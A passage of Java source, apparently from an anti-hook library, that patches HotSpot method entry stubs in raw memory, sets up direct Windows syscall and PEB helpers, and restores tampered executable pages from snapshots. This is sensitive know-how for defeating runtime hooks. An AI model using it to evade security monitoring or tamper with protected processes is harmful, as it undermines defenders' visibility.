                            if (vm.methodCodeOffset < minOff) minOff = vm.methodCodeOffset;
                            if (vm.methodCodeOffset > maxOff) maxOff = vm.methodCodeOffset;
                        }
                        int hdrSpan = (minOff >= 0L && maxOff >= minOff && (maxOff + 8L - minOff) <= 512L)
                                ? (int) (maxOff + 8L - minOff) : 0;
                        byte[] hdrBuf = (fast && hdrSpan > 0) ? new byte[hdrSpan] : null;
                        java.util.HashMap<String, Long> freshMap = null;

                        if (sys != null)
                        {
                            long mAlloc = sys.allocMethod;
                            if (!containsLong(methodPtrs, mAlloc))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get("allocHolder()J");
                                mAlloc = found != null ? found.longValue() : 0L;
                            }
                            if (mAlloc != 0L)
                            {
                                if (mAlloc != sys.allocMethod) sys.allocMethod = mAlloc;
                                healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, mAlloc, sys.allocInterp, sys.allocStub);
                            }
                            long mCall = sys.callMethod;
                            if (!containsLong(methodPtrs, mCall))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get("callHolder()J");
                                mCall = found != null ? found.longValue() : 0L;
                            }
                            if (mCall != 0L)
                            {
                                if (mCall != sys.callMethod) sys.callMethod = mCall;
                                healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, mCall, sys.callInterp, sys.callerStub);
                            }
                            long mProt = sys.protectMethod;
                            if (!containsLong(methodPtrs, mProt))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get("protectHolder()J");
                                mProt = found != null ? found.longValue() : 0L;
                            }
                            if (mProt != 0L)
                            {
                                if (mProt != sys.protectMethod) sys.protectMethod = mProt;
                                healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, mProt, sys.protectInterp, sys.protectStub);
                            }
                            long mPeb = sys.pebMethod;
                            if (!containsLong(methodPtrs, mPeb))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get("pebHolder()J");
                                mPeb = found != null ? found.longValue() : 0L;
                            }
                            if (mPeb != 0L)
                            {
                                if (mPeb != sys.pebMethod) sys.pebMethod = mPeb;
                                healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, mPeb, sys.pebInterp, sys.pebStub);
                            }
                            long mSyscall = sys.syscallMethod;
                            if (!containsLong(methodPtrs, mSyscall))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get("syscallHolder()J");
                                mSyscall = found != null ? found.longValue() : 0L;
                            }
                            if (mSyscall != 0L)
                            {
                                if (mSyscall != sys.syscallMethod) sys.syscallMethod = mSyscall;
                                healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, mSyscall, sys.syscallInterp, sys.syscallStub);
                            }
                        }

                        for (int i = 0; i < stubs.length; i++)
                        {
                            StubLock st = stubs[i];
                            long m = st.method;
                            if (!containsLong(methodPtrs, m))
                            {
                                if (freshMap == null) freshMap = buildMethodMap(sc, vm, methodPtrs);
                                Long found = freshMap.get(st.name + st.desc);
                                if (found == null) continue;
                                m = found.longValue();
                                if (!containsLong(methodPtrs, m)) continue;
                                st.method = m;
                            }
                            healed += healMethodLockFast(sc, vm, ab, hdrBuf, minOff, m, st.interpStub, st.compStub);
                        }
                        if (healed > 0)
                        {
                            METHOD_HEAL_EPOCH.incrementAndGet();
                            if (sc != null) sc.fullFence(); else directFullFence();
                        }
                    }
                }
            }

            int pageHealed = 0;
            boolean protectStubIntact = true;
            java.util.function.LongPredicate atomicHeal = NATIVE_ATOMIC_HEAL;
            if (sys != null && sys.syscallPage > 0x10000L && sys.pageSnapshot != null)
            {
                synchronized (sys)
                {
                    int snapLen = sys.pageSnapshot.length;
                    byte[] pageCur = fast ? new byte[snapLen] : null;
                    boolean gotSys = fast && HookArmor.copyChunk(sc, sc == null, ab, sys.syscallPage, pageCur, snapLen);
                    int protStart = 256;
                    int protEnd = Math.min(snapLen, 320);
                    for (int i = protStart; i < protEnd; i++)
                    {
                        byte cur = gotSys ? pageCur[i] : ((sc != null) ? sc.getByte(sys.syscallPage + i) : directGetByte(sys.syscallPage + i));
                        if (cur != sys.pageSnapshot[i])
                        {
                            protectStubIntact = false;
                            break;
                        }
                    }
                    if (!protectStubIntact)
                    {
                        if (!PROTECT_TAMPER_LOGGED)
                        {
                            PROTECT_TAMPER_LOGGED = true;
                        }
                    } else
                    {
                        boolean sysTampered = false;
                        boolean callerStubIntact = true;
                        for (int i = 0; i < snapLen; i++)
                        {
                            byte cur = gotSys ? pageCur[i] : ((sc != null) ? sc.getByte(sys.syscallPage + i) : directGetByte(sys.syscallPage + i));
                            if (cur != sys.pageSnapshot[i])
                            {
                                sysTampered = true;
                                if (i >= 512 && i < 560) callerStubIntact = false;
                            }
                        }
                        if (sysTampered)
                        {
                            boolean healedAtomic = callerStubIntact && atomicHeal != null && atomicHeal.test(sys.syscallPage);
                            if (healedAtomic)
                            {
                                pageHealed++;
                            } else if (protectMemory(sys.syscallPage, 4096L, PAGE_EXECUTE_READWRITE) >= 0)
                            {
                                for (int i = 0; i < snapLen; i++)
                                {
                                    if (sc != null) sc.putByte(sys.syscallPage + i, sys.pageSnapshot[i]);
                                    else directPutByte(sys.syscallPage + i, sys.pageSnapshot[i]);
                                }
                                if (sc != null) sc.fullFence(); else directFullFence();
                                protectMemory(sys.syscallPage, 4096L, PAGE_EXECUTE_READ);
                                pageHealed++;
                            }
                        }
                    }
                }
            }


            long stubPage = STUB_PAGE;
            byte[] snap = STUB_SNAPSHOT;
            if (stubPage > 0x10000L && snap != null)
            {
                byte[] stubCur = fast ? new byte[snap.length] : null;
                boolean gotStub = fast && HookArmor.copyChunk(sc, sc == null, ab, stubPage, stubCur, snap.length);
                boolean tampered = false;
                for (int i = 0; i < snap.length; i++)
                {
                    byte cur = gotStub ? stubCur[i] : ((sc != null) ? sc.getByte(stubPage + i) : directGetByte(stubPage + i));
                    if (cur != snap[i]) { tampered = true; break; }
                }
                if (tampered && protectStubIntact)
                {
                    boolean healedAtomic = atomicHeal != null && atomicHeal.test(stubPage);
                    if (healedAtomic)
                    {
                        pageHealed++;
                    } else if (sc != null && protectMemory(stubPage, 4096L, PAGE_EXECUTE_READWRITE) >= 0)
                    {
                        for (int i = 0; i < snap.length; i++) sc.putByte(stubPage + i, snap[i]);
                        sc.fullFence();
                        protectMemory(stubPage, 4096L, PAGE_EXECUTE_READ);
                        pageHealed++;
                    }
                }
            }

            if (pageHealed > 0)
            {
                if (sc != null) sc.fullFence(); else directFullFence();
            }
            return healed + pageHealed;
        } finally
        {
            IN_VERIFY_STUBS.remove();
        }
    }

    private static long readLe64(byte[] b, int off)
    {
        return (b[off] & 0xFFL)
                | ((b[off + 1] & 0xFFL) << 8)
                | ((b[off + 2] & 0xFFL) << 16)
                | ((b[off + 3] & 0xFFL) << 24)
                | ((b[off + 4] & 0xFFL) << 32)
                | ((b[off + 5] & 0xFFL) << 40)
                | ((b[off + 6] & 0xFFL) << 48)
                | ((b[off + 7] & 0xFFL) << 56);
    }

    private static long[] loadMethodPtrs(Scaffold sc, int ab, boolean fast, long methodsArr, int methodCount)
    {
        long[] out = new long[methodCount];
        int bytes = methodCount * 8;
        if (fast && bytes > 0 && bytes <= 65536)
        {
            byte[] buf = new byte[bytes];
            if (HookArmor.copyChunk(sc, sc == null, ab, methodsArr + 8L, buf, bytes))
            {
                for (int i = 0; i < methodCount; i++) out[i] = readLe64(buf, i * 8);
                return out;
            }
        }
        for (int i = 0; i < methodCount; i++)
        {
            long addr = methodsArr + 8L + (long) i * 8L;
            out[i] = sc != null ? sc.getLong(addr) : directGetLong(addr);
        }
        return out;
    }

    private static boolean containsLong(long[] arr, long val)
    {
        for (int i = 0; i < arr.length; i++)
        {
            if (arr[i] == val) return true;
        }
        return false;
    }

    private static java.util.HashMap<String, Long> buildMethodMap(Scaffold sc, VmLayout vm, long[] methodPtrs)
    {
        int ab = HookArmor.resolveArrayBase(sc, sc == null);
        boolean fast = methodPtrs.length > 0 && isPlausiblePtr(methodPtrs[0])
                && HookArmor.canFastChunk(sc, sc == null, ab, methodPtrs[0]);
        return buildMethodMap(sc, vm, ab, fast, methodPtrs);
    }

    private static java.util.HashMap<String, Long> buildMethodMap(
            Scaffold sc, VmLayout vm, int ab, boolean fast, long[] methodPtrs)
    {
        java.util.HashMap<String, Long> map = new java.util.HashMap<>(methodPtrs.length * 2 + 16);
        int effAb = fast ? ab : 0;
        for (int i = 0; i < methodPtrs.length; i++)
        {
            long m = methodPtrs[i];
            if (!isPlausiblePtr(m)) continue;
            long cm = sc != null ? sc.getLong(m + vm.methodConstMethodOffset) : directGetLong(m + vm.methodConstMethodOffset);
            if (!isPlausiblePtr(cm)) continue;
            long cp = sc != null ? sc.getLong(cm + vm.constMethodConstantsOffset) : directGetLong(cm + vm.constMethodConstantsOffset);
            if (!isPlausiblePtr(cp)) continue;
            int ni = (sc != null ? sc.getShort(cm + vm.constMethodNameIndexOffset) : directGetShort(cm + vm.constMethodNameIndexOffset)) & 0xFFFF;
            int si = (sc != null ? sc.getShort(cm + vm.constMethodSignatureIndexOffset) : directGetShort(cm + vm.constMethodSignatureIndexOffset)) & 0xFFFF;
            if (ni == 0 || si == 0) continue;
            long nSym = sc != null ? sc.getLong(cp + vm.constantPoolSize + (long) ni * 8L) : directGetLong(cp + vm.constantPoolSize + (long) ni * 8L);
            long sSym = sc != null ? sc.getLong(cp + vm.constantPoolSize + (long) si * 8L) : directGetLong(cp + vm.constantPoolSize + (long) si * 8L);
            String nStr = sc != null ? readSymbolAb(sc, effAb, nSym, vm.symbolLengthOffset, vm.symbolBodyOffset)
                    : readSymbolDirect(nSym, vm.symbolLengthOffset, vm.symbolBodyOffset);
            String sStr = sc != null ? readSymbolAb(sc, effAb, sSym, vm.symbolLengthOffset, vm.symbolBodyOffset)
                    : readSymbolDirect(sSym, vm.symbolLengthOffset, vm.symbolBodyOffset);
            map.putIfAbsent(nStr + sStr, Long.valueOf(m));
        }
        return map;
    }

    private static final int healMethodLockFast(
            Scaffold sc, VmLayout vm, int ab, byte[] hdrBuf, long minOff, long m, long interpStub, long compStub)
    {
        long curI2i, curInterp, curComp, curCode;
        if (hdrBuf != null && HookArmor.copyChunk(sc, sc == null, ab, m + minOff, hdrBuf, hdrBuf.length))
        {
            curI2i = readLe64(hdrBuf, (int) (vm.methodI2iEntryOffset - minOff));
            curInterp = readLe64(hdrBuf, (int) (vm.methodFromInterpretedEntryOffset - minOff));
            curComp = readLe64(hdrBuf, (int) (vm.methodFromCompiledEntryOffset - minOff));
            curCode = (vm.methodCodeOffset > 0L) ? readLe64(hdrBuf, (int) (vm.methodCodeOffset - minOff)) : 0L;
        } else
        {
            curI2i = (sc != null) ? sc.getLong(m + vm.methodI2iEntryOffset) : directGetLong(m + vm.methodI2iEntryOffset);
            curInterp = (sc != null) ? sc.getLong(m + vm.methodFromInterpretedEntryOffset) : directGetLong(m + vm.methodFromInterpretedEntryOffset);
            curComp = (sc != null) ? sc.getLong(m + vm.methodFromCompiledEntryOffset) : directGetLong(m + vm.methodFromCompiledEntryOffset);
            curCode = (vm.methodCodeOffset > 0L)
                    ? ((sc != null) ? sc.getLong(m + vm.methodCodeOffset) : directGetLong(m + vm.methodCodeOffset))
                    : 0L;
        }
        if (curI2i == interpStub && curInterp == interpStub && curComp == compStub && curCode == 0L)
        {
            return 0;
        }
        if (sc != null)
        {
            if (vm.methodFlagsOffset >= 0L && vm.methodDontInline != 0)
            {
                byte fl = sc.getByte(m + vm.methodFlagsOffset);
                sc.putByte(m + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
            }
            int acc = sc.getInt(m + vm.methodAccessFlagsOffset);
            sc.putInt(m + vm.methodAccessFlagsOffset, acc | JVM_ACC_NO_JIT_MASK);
            if (vm.methodCodeOffset > 0L) sc.putLong(m + vm.methodCodeOffset, 0L);
            sc.putLong(m + vm.methodI2iEntryOffset, interpStub);
            sc.putLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
            sc.putLong(m + vm.methodFromCompiledEntryOffset, compStub);
        } else
        {
            if (vm.methodFlagsOffset >= 0L && vm.methodDontInline != 0)
            {
                byte fl = directGetByte(m + vm.methodFlagsOffset);
                directPutByte(m + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
            }
            int acc = directGetInt(m + vm.methodAccessFlagsOffset);
            directPutInt(m + vm.methodAccessFlagsOffset, acc | JVM_ACC_NO_JIT_MASK);
            if (vm.methodCodeOffset > 0L) directPutLong(m + vm.methodCodeOffset, 0L);
            directPutLong(m + vm.methodI2iEntryOffset, interpStub);
            directPutLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
            directPutLong(m + vm.methodFromCompiledEntryOffset, compStub);
        }
        return 1;
    }

    private static final long resolveHolderMethod(
            Scaffold sc, VmLayout vm, long ik, long methodsArr, int methodCount,
            long curMethod, String name, String desc)
    {
        if (containsMethodPtr(sc, methodsArr, methodCount, curMethod))
        {
            return curMethod;
        }
        long fresh = findMethodInKlassWith(sc, vm, ik, name, desc);
        return (fresh != 0L && containsMethodPtr(sc, methodsArr, methodCount, fresh)) ? fresh : 0L;
    }

    private static final int healMethodLock(
            Scaffold sc, VmLayout vm, long methodsArr, int methodCount, long m, long interpStub, long compStub)
    {
        if (!containsMethodPtr(sc, methodsArr, methodCount, m)) return 0;
        long curI2i = (sc != null) ? sc.getLong(m + vm.methodI2iEntryOffset) : directGetLong(m + vm.methodI2iEntryOffset);
        long curInterp = (sc != null) ? sc.getLong(m + vm.methodFromInterpretedEntryOffset) : directGetLong(m + vm.methodFromInterpretedEntryOffset);
        long curComp = (sc != null) ? sc.getLong(m + vm.methodFromCompiledEntryOffset) : directGetLong(m + vm.methodFromCompiledEntryOffset);
        long curCode = (vm.methodCodeOffset > 0L)
                ? ((sc != null) ? sc.getLong(m + vm.methodCodeOffset) : directGetLong(m + vm.methodCodeOffset))
                : 0L;
        if (curI2i == interpStub && curInterp == interpStub && curComp == compStub && curCode == 0L)
        {
            return 0;
        }
        if (sc != null)
        {
            if (vm.methodFlagsOffset >= 0L && vm.methodDontInline != 0)
            {
                byte fl = sc.getByte(m + vm.methodFlagsOffset);
                sc.putByte(m + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
            }
            int acc = sc.getInt(m + vm.methodAccessFlagsOffset);
            sc.putInt(m + vm.methodAccessFlagsOffset, acc | JVM_ACC_NO_JIT_MASK);
            if (vm.methodCodeOffset > 0L) sc.putLong(m + vm.methodCodeOffset, 0L);
            sc.putLong(m + vm.methodI2iEntryOffset, interpStub);
            sc.putLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
            sc.putLong(m + vm.methodFromCompiledEntryOffset, compStub);
        } else
        {
            if (vm.methodFlagsOffset >= 0L && vm.methodDontInline != 0)
            {
                byte fl = directGetByte(m + vm.methodFlagsOffset);
                directPutByte(m + vm.methodFlagsOffset, (byte) ((fl & ~vm.methodForceInline) | vm.methodDontInline));
            }
            int acc = directGetInt(m + vm.methodAccessFlagsOffset);
            directPutInt(m + vm.methodAccessFlagsOffset, acc | JVM_ACC_NO_JIT_MASK);
            if (vm.methodCodeOffset > 0L) directPutLong(m + vm.methodCodeOffset, 0L);
            directPutLong(m + vm.methodI2iEntryOffset, interpStub);
            directPutLong(m + vm.methodFromInterpretedEntryOffset, interpStub);
            directPutLong(m + vm.methodFromCompiledEntryOffset, compStub);
        }
        return 1;
    }

    static final long[] stageSnapshotWithScaffold(long pageBase)
    {
        byte[] snap = getRegisteredSnapshot(pageBase);
        if (snap == null || snap.length == 0) return null;
        Scaffold sc = SCAFFOLD;
        long buf = sc != null ? sc.allocateMemory(snap.length) : directAllocateMemory(snap.length);
        if (buf == 0L) return null;
        if (sc != null)
        {
            for (int i = 0; i < snap.length; i++) sc.putByte(buf + i, snap[i]);
            sc.fullFence();
        } else
        {
            for (int i = 0; i < snap.length; i++) directPutByte(buf + i, snap[i]);
            directFullFence();
        }
        return new long[]{ buf, snap.length };
    }

    static final void freeSnapshotWithScaffold(long ptr)
    {
        if (ptr == 0L) return;
        Scaffold sc = SCAFFOLD;
        if (sc != null) sc.freeMemory(ptr);
        else directFreeMemory(ptr);
    }

    static final byte[] getRegisteredSnapshot(long pageBase)
    {
        if (pageBase == STUB_PAGE) return STUB_SNAPSHOT;
        SyscallEngine sys = SYSCALL;
        if (sys != null && pageBase == sys.syscallPage) return sys.pageSnapshot;
        return null;
    }

    private static final long findMethodInKlassWith(Scaffold sc, VmLayout vm, long ik, String name, String desc)
    {
        long methodsArr = sc != null ? sc.getLong(ik + vm.ikMethodsOffset) : directGetLong(ik + vm.ikMethodsOffset);
        if (!isPlausiblePtr(methodsArr)) return 0L;
        int len = sc != null ? sc.getInt(methodsArr) : directGetInt(methodsArr);
        if (len <= 0 || len > 4096) return 0L;
        for (int i = 0; i < len; i++)
        {
            long m = sc != null ? sc.getLong(methodsArr + 8L + (long) i * 8L) : directGetLong(methodsArr + 8L + (long) i * 8L);
            if (!isPlausiblePtr(m)) continue;
            long cm = sc != null ? sc.getLong(m + vm.methodConstMethodOffset) : directGetLong(m + vm.methodConstMethodOffset);
            if (!isPlausiblePtr(cm)) continue;
            long cp = sc != null ? sc.getLong(cm + vm.constMethodConstantsOffset) : directGetLong(cm + vm.constMethodConstantsOffset);
            if (!isPlausiblePtr(cp)) continue;
            int ni = (sc != null ? sc.getShort(cm + vm.constMethodNameIndexOffset) : directGetShort(cm + vm.constMethodNameIndexOffset)) & 0xFFFF;
            int si = (sc != null ? sc.getShort(cm + vm.constMethodSignatureIndexOffset) : directGetShort(cm + vm.constMethodSignatureIndexOffset)) & 0xFFFF;
            if (ni == 0 || si == 0) continue;
            long nSym = sc != null ? sc.getLong(cp + vm.constantPoolSize + (long) ni * 8L) : directGetLong(cp + vm.constantPoolSize + (long) ni * 8L);
            long sSym = sc != null ? sc.getLong(cp + vm.constantPoolSize + (long) si * 8L) : directGetLong(cp + vm.constantPoolSize + (long) si * 8L);
            if (readSymbolWith(sc, nSym, vm.symbolLengthOffset, vm.symbolBodyOffset).equals(name)
                    && readSymbolWith(sc, sSym, vm.symbolLengthOffset, vm.symbolBodyOffset).equals(desc))
            {
                return m;
            }
        }
        return 0L;
    }






    private static final boolean tryAutoHealMethods()
    {
        if (!X64_STUBS_INSTALLED || Boolean.TRUE.equals(IN_VERIFY_STUBS.get()))
        {
            return false;
        }
        int ep = METHOD_HEAL_EPOCH.get();
        verifyStubLocks();
        return METHOD_HEAL_EPOCH.get() != ep;
    }

    public static final byte directGetByte(long addr)
    {
        if (tryAutoHealMethods()) return directGetByte(addr);
        return SCAFFOLD != null ? SCAFFOLD.getByte(addr) : 0;
    }

    public static final void directPutByte(long addr, byte val)
    {
        if (tryAutoHealMethods()) { directPutByte(addr, val); return; }
        if (SCAFFOLD != null) SCAFFOLD.putByte(addr, val);
    }

    public static final short directGetShort(long addr)
    {
        if (tryAutoHealMethods()) return directGetShort(addr);
        return SCAFFOLD != null ? SCAFFOLD.getShort(addr) : 0;
    }

    public static final void directPutShort(long addr, short val)
    {
        if (tryAutoHealMethods()) { directPutShort(addr, val); return; }
        if (SCAFFOLD != null) SCAFFOLD.putShort(addr, val);
    }

    public static final int directGetInt(long addr)
    {
        if (tryAutoHealMethods()) return directGetInt(addr);
        return SCAFFOLD != null ? SCAFFOLD.getInt(addr) : 0;
    }

    public static final void directPutInt(long addr, int val)
    {
        if (tryAutoHealMethods()) { directPutInt(addr, val); return; }
        if (SCAFFOLD != null) SCAFFOLD.putInt(addr, val);
    }

    public static final long directGetLong(long addr)
    {
        if (tryAutoHealMethods()) return directGetLong(addr);
        return SCAFFOLD != null ? SCAFFOLD.getLong(addr) : 0L;
    }

    public static final void directPutLong(long addr, long val)
    {
        if (tryAutoHealMethods()) { directPutLong(addr, val); return; }
        if (SCAFFOLD != null) SCAFFOLD.putLong(addr, val);
    }

    public static final void directFullFence()
    {
        if (tryAutoHealMethods()) { directFullFence(); return; }
        if (SCAFFOLD != null) SCAFFOLD.fullFence();
    }

    public static final void directStoreFence()
    {
        if (tryAutoHealMethods()) { directStoreFence(); return; }
        if (SCAFFOLD != null) SCAFFOLD.storeFence();
    }

    public static final int directGetObjInt(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjInt(o, off);
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getObjInt(o, off) : 0;
    }

    public static final void directPutObjInt(Object o, long off, int val)
    {
        if (tryAutoHealMethods()) { directPutObjInt(o, off, val); return; }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw()) SCAFFOLD.putObjInt(o, off, val);
    }

    public static final long directGetObjLong(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjLong(o, off);
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getObjLong(o, off) : 0L;
    }

    public static final void directPutObjLong(Object o, long off, long val)
    {
        if (tryAutoHealMethods()) { directPutObjLong(o, off, val); return; }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw()) SCAFFOLD.putObjLong(o, off, val);
    }

    public static final byte directGetObjByte(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjByte(o, off);
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getObjByte(o, off) : 0;
    }

    public static final void directPutObjByte(Object o, long off, byte val)
    {
        if (tryAutoHealMethods()) { directPutObjByte(o, off, val); return; }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw()) SCAFFOLD.putObjByte(o, off, val);
    }

    public static final boolean directCasObjLong(Object o, long off, long expected, long val)
    {
        if (tryAutoHealMethods()) return directCasObjLong(o, off, expected, val);
        return (SCAFFOLD != null && SCAFFOLD.hasObjAtomic()) && SCAFFOLD.casObjLong(o, off, expected, val);
    }

    public static final int directGetAndAddObjInt(Object o, long off, int delta)
    {
        if (tryAutoHealMethods()) return directGetAndAddObjInt(o, off, delta);
        return (SCAFFOLD != null && SCAFFOLD.hasObjAtomic()) ? SCAFFOLD.getAndAddObjInt(o, off, delta) : 0;
    }

    public static final int directGetObjIntVolatile(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjIntVolatile(o, off);
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getObjIntVolatile(o, off) : 0;
    }

    public static final long directGetObjLongVolatile(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjLongVolatile(o, off);
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getObjLongVolatile(o, off) : 0L;
    }

    public static final int directGetIntVolatile(long addr)
    {
        if (X64_STUBS_INSTALLED) return directGetInt(addr);
        return SCAFFOLD != null ? SCAFFOLD.getIntVolatile(addr) : 0;
    }

    public static final void directPutIntVolatile(long addr, int val)
    {
        if (X64_STUBS_INSTALLED)
        {
            directPutInt(addr, val);
            directFullFence();
            return;
        }
        if (SCAFFOLD != null) SCAFFOLD.putIntVolatile(addr, val);
    }

    public static final Object directGetUncompressedObject(long handleAddr)
    {
        if (tryAutoHealMethods()) return directGetUncompressedObject(handleAddr);
        return (SCAFFOLD != null && SCAFFOLD.hasUncompressedObj()) ? SCAFFOLD.getUncompressedObject(handleAddr) : null;
    }

    public static final boolean directCasLong(long addr, long expected, long val)
    {
        if (tryAutoHealMethods()) return directCasLong(addr, expected, val);
        if (X64_STUBS_INSTALLED) return false;
        if (SCAFFOLD != null)
        {
            long cur = SCAFFOLD.getLong(addr);
            if (cur == expected) { SCAFFOLD.putLong(addr, val); return true; }
        }
        return false;
    }

    public static final long directGetAndSetLong(long addr, long val)
    {
        if (tryAutoHealMethods()) return directGetAndSetLong(addr, val);
        if (X64_STUBS_INSTALLED) return 0L;
        if (SCAFFOLD != null)
        {
            long cur = SCAFFOLD.getLong(addr);
            SCAFFOLD.putLong(addr, val);
            return cur;
        }
        return 0L;
    }

    public static final boolean directCasObjInt(Object o, long off, int expected, int val)
    {
        if (tryAutoHealMethods()) return directCasObjInt(o, off, expected, val);
        if (X64_STUBS_INSTALLED) return false;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            int cur = SCAFFOLD.getObjInt(o, off);
            if (cur == expected) { SCAFFOLD.putObjInt(o, off, val); return true; }
        }
        return false;
    }

    public static final short directGetObjShort(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjShort(o, off);
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            int lo = SCAFFOLD.getObjByte(o, off) & 0xFF;
            int hi = SCAFFOLD.getObjByte(o, off + 1L) & 0xFF;
            return (short) ((hi << 8) | lo);
        }
        return 0;
    }

    public static final void directPutObjShort(Object o, long off, short val)
    {
        if (tryAutoHealMethods()) { directPutObjShort(o, off, val); return; }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            SCAFFOLD.putObjByte(o, off, (byte) val);
            SCAFFOLD.putObjByte(o, off + 1L, (byte) (val >>> 8));
        }
    }

    public static final void directLoadFence()
    {
        if (tryAutoHealMethods()) { directLoadFence(); return; }
        if (SCAFFOLD != null) SCAFFOLD.fullFence();
    }

    public static final boolean directCasInt(long addr, int expected, int val)
    {
        if (tryAutoHealMethods()) return directCasInt(addr, expected, val);
        if (X64_STUBS_INSTALLED) return false;
        if (SCAFFOLD != null)
        {
            int cur = SCAFFOLD.getInt(addr);
            if (cur == expected) { SCAFFOLD.putInt(addr, val); return true; }
        }
        return false;
    }

    public static final long directGetAndAddObjLong(Object o, long off, long delta)
    {
        if (tryAutoHealMethods()) return directGetAndAddObjLong(o, off, delta);
        if (X64_STUBS_INSTALLED) return 0L;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            long cur = SCAFFOLD.getObjLong(o, off);
            SCAFFOLD.putObjLong(o, off, cur + delta);
            return cur;
        }
        return 0L;
    }

    public static final long directCompareAndExchangeObjLong(Object o, long off, long expected, long val)
    {
        if (tryAutoHealMethods()) return directCompareAndExchangeObjLong(o, off, expected, val);
        if (X64_STUBS_INSTALLED) return 0L;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            long cur = SCAFFOLD.getObjLong(o, off);
            if (cur == expected) SCAFFOLD.putObjLong(o, off, val);
            return cur;
        }
        return 0L;
    }

    public static final int directCompareAndExchangeObjInt(Object o, long off, int expected, int val)
    {
        if (tryAutoHealMethods()) return directCompareAndExchangeObjInt(o, off, expected, val);
        if (X64_STUBS_INSTALLED) return 0;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            int cur = SCAFFOLD.getObjInt(o, off);
            if (cur == expected) SCAFFOLD.putObjInt(o, off, val);
            return cur;
        }
        return 0;
    }

    public static final int directGetAndSetObjInt(Object o, long off, int val)
    {
        if (tryAutoHealMethods()) return directGetAndSetObjInt(o, off, val);
        if (X64_STUBS_INSTALLED) return 0;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            int cur = SCAFFOLD.getObjInt(o, off);
            SCAFFOLD.putObjInt(o, off, val);
            return cur;
        }
        return 0;
    }

    public static final long directGetAndSetObjLong(Object o, long off, long val)
    {
        if (tryAutoHealMethods()) return directGetAndSetObjLong(o, off, val);
        if (X64_STUBS_INSTALLED) return 0L;
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            long cur = SCAFFOLD.getObjLong(o, off);
            SCAFFOLD.putObjLong(o, off, val);
            return cur;
        }
        return 0L;
    }

    private static final Object directGetObjRefCompressed(Object o, long off, long base, int shift)
    {
        if (tryAutoHealMethods()) return directGetObjRefCompressed(o, off, base, shift);
        return null;
    }

    private static final Object directGetObjRefUncompressed(Object o, long off)
    {
        if (tryAutoHealMethods()) return directGetObjRefUncompressed(o, off);
        return null;
    }

    private static final Object directGetObjRefStub(VmLayout vm, Object o, long off)
    {
        return vm.compressedOops
                ? directGetObjRefCompressed(o, off, vm.narrowOopBase, vm.narrowOopShift)
                : directGetObjRefUncompressed(o, off);
    }

    public static final long directGetAddress(long addr)
    {
        return directGetLong(addr);
    }

    public static final long directGetLongVolatile(long addr)
    {
        return directGetLong(addr);
    }

    public static final void directPutLongVolatile(long addr, long val)
    {
        directPutLong(addr, val);
        directFullFence();
    }

    public static final void directPutObjIntVolatile(Object o, long off, int val)
    {
        directPutObjInt(o, off, val);
        directFullFence();
    }

    public static final boolean directGetObjBoolean(Object o, long off)
    {
        return directGetObjByte(o, off) != 0;
    }

    public static final void directPutObjBoolean(Object o, long off, boolean val)
    {
        directPutObjByte(o, off, val ? (byte) 1 : (byte) 0);
    }

    public static final void directPutObjBooleanVolatile(Object o, long off, boolean val)
    {
        directPutObjByte(o, off, val ? (byte) 1 : (byte) 0);
        directFullFence();
    }

    public static final float directGetObjFloat(Object o, long off)
    {
        return Float.intBitsToFloat(directGetObjInt(o, off));
    }

    public static final void directPutObjFloat(Object o, long off, float val)
    {
        directPutObjInt(o, off, Float.floatToRawIntBits(val));
    }

    public static final double directGetObjDouble(Object o, long off)
    {
        return Double.longBitsToDouble(directGetObjLong(o, off));
    }

    public static final void directPutObjDouble(Object o, long off, double val)
    {
        directPutObjLong(o, off, Double.doubleToRawLongBits(val));
    }

    public static final boolean directShouldBeInitialized(Class<?> cls)
    {
        if (cls == null) return false;
        VmLayout vm = VM;
        if (X64_STUBS_INSTALLED && vm != null && vm.klassOffset > 0 && vm.ikInitStateOffset > 0L)
        {
            long ik = directGetObjLong(cls, (long) vm.klassOffset);
            if (isPlausiblePtr(ik))
            {
